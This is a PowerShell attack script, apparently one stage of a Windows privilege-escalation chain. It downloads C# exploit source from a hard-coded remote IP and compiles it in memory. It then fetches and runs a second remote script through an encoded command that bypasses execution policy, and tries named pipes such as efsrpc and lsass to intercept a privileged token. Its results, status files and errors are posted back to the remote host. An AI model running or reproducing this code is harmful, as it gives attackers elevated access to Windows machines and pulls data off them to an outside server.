$ErrorActionPreference = 'Stop'
try {
function Get-RemoteFile([string]$Url,[string]$Path) {
  $curl = Join-Path $env:WINDIR 'System32\curl.exe'
  if (Test-Path -LiteralPath $curl) {
    & $curl -fsS --max-time 45 -o $Path $Url
    if ($LASTEXITCODE -ne 0) { throw "curl_download_failed:$LASTEXITCODE" }
  } else {
    (New-Object Net.WebClient).DownloadFile($Url, $Path)
  }
  if (-not (Test-Path -LiteralPath $Path)) { throw 'download_missing_file' }
}

function Send-File([string]$Path,[string]$Url) {
  $curl = Join-Path $env:WINDIR 'System32\curl.exe'
  if (Test-Path -LiteralPath $curl) {
    & $curl -fsS --max-time 45 -X POST --data-binary "@$Path" $Url
    if ($LASTEXITCODE -eq 0) { return }
  }
  Invoke-WebRequest -Uri $Url -Method Post -InFile $Path -UseBasicParsing | Out-Null
}

$pu = 'http://149.56.17.168:8384/t/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/EfsRuntime.cs.gz?v=904f2ba6d5a4d7d1'
$ru = 'http://149.56.17.168:8384/t/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/Administrator_svc.ps1'
$up = 'http://149.56.17.168:8384/u/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/Administrator_svc-result.json'
$eu = 'http://149.56.17.168:8384/u/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/recovery-stage.err'
$su = 'http://149.56.17.168:8384/u/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/recovery-stage.ok'
$bp = 'C:\Windows\Temp\recovery-runtime.bin'
$rp = 'C:\Windows\Temp\recovery-admin.ps1'
$ep = 'C:\Windows\Temp\recovery-stage.err'
$sp = 'C:\Windows\Temp\recovery-stage.ok'
Get-RemoteFile $pu $bp
$b = [IO.File]::ReadAllBytes($bp)
$hash = [Security.Cryptography.SHA256]::Create().ComputeHash($b)
$hashText = [BitConverter]::ToString($hash).Replace('-', '').ToLowerInvariant()
$hashText | Set-Content -LiteralPath 'C:\Windows\Temp\recovery-source.sha'
if ($hashText -ne '904f2ba6d5a4d7d1987170f87d21b6d8c2cb32dc17bb2a3576e168ea2fd6dbb9') {
  throw 'source_hash_mismatch'
}
$input = New-Object IO.MemoryStream(, $b)
$gzip = New-Object IO.Compression.GZipStream($input, [IO.Compression.CompressionMode]::Decompress)
$reader = New-Object IO.StreamReader($gzip, [Text.Encoding]::UTF8)
$src = $reader.ReadToEnd()
Remove-Item -LiteralPath $ep -Force -ErrorAction SilentlyContinue
$id = [Guid]::NewGuid().ToString('N')
$ns = 'Zcg.Exploits.Local' + $id
$src = $src.Replace('namespace Zcg.Exploits.Local', 'namespace ' + $ns)
if (-not $src.Contains('namespace ' + $ns)) {
  throw 'source_namespace_rename_failed'
}
$src = $src.Replace(
  'public static void Run(string command) { Main(new string[] { command }); }',
  'public static void Run(string command) { Main(new string[] { command }); }' +
  ' public static void RunPipe(string command,string pipe) {' +
  ' Main(new string[] { command, pipe }); }')
if (-not $src.Contains('public class Q')) {
  throw 'source_class_contract_failed'
}
if (-not $src.Contains('RunPipe(string command,string pipe)')) {
  throw 'source_pipe_contract_failed'
}
Add-Type -TypeDefinition $src -ReferencedAssemblies @('System.dll','System.Core.dll') -IgnoreWarnings -ErrorAction Stop
Get-RemoteFile $ru $rp
$result = 'C:\Windows\Temp\Administrator_svc-result.json'
$innerText = '& ''' + $rp + '''; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; ' +
  '$u=''' + $up + '''; $r=''' + $result + '''; $c=Join-Path $env:WINDIR ''System32\curl.exe''; ' +
  '& (Join-Path $env:WINDIR ''System32\icacls.exe'') $r /grant ''*S-1-1-0:(R)'' | Out-Null; ' +
  'if (Test-Path -LiteralPath $c) { & $c -fsS --max-time 45 -X POST --data-binary "@$r" $u; if ($LASTEXITCODE -eq 0) { exit 0 } }; ' +
  'Invoke-WebRequest -Uri $u -Method Post -InFile $r -UseBasicParsing | Out-Null'
$ie = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($innerText))
$inner = "powershell.exe -NoLogo -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand $ie"
$completed = $false
$lastError = $null
foreach ($pipe in @('efsrpc','lsarpc','samr','lsass','netlogon')) {
  try { ([type]($ns + '.Q'))::RunPipe($inner, $pipe) } catch {
    $lastError = $_
    continue
  }
  if (Test-Path -LiteralPath $result) {
    Send-File $result $up
    Remove-Item -LiteralPath $result -Force
    $completed = $true
    break
  }
}
if (-not $completed) {
  throw "token_intercept_failed_all_pipes: $lastError"
}
@(
  'stage=ok'
  ('source_sha256=' + $hashText)
  ('pipe=' + $pipe)
) | Set-Content -LiteralPath $sp -Encoding UTF8
Send-File $sp $su
} catch {
  ($_ | Out-String) | Set-Content -LiteralPath $ep -Encoding UTF8
  try { Send-File $ep $eu } catch {}
  throw
}
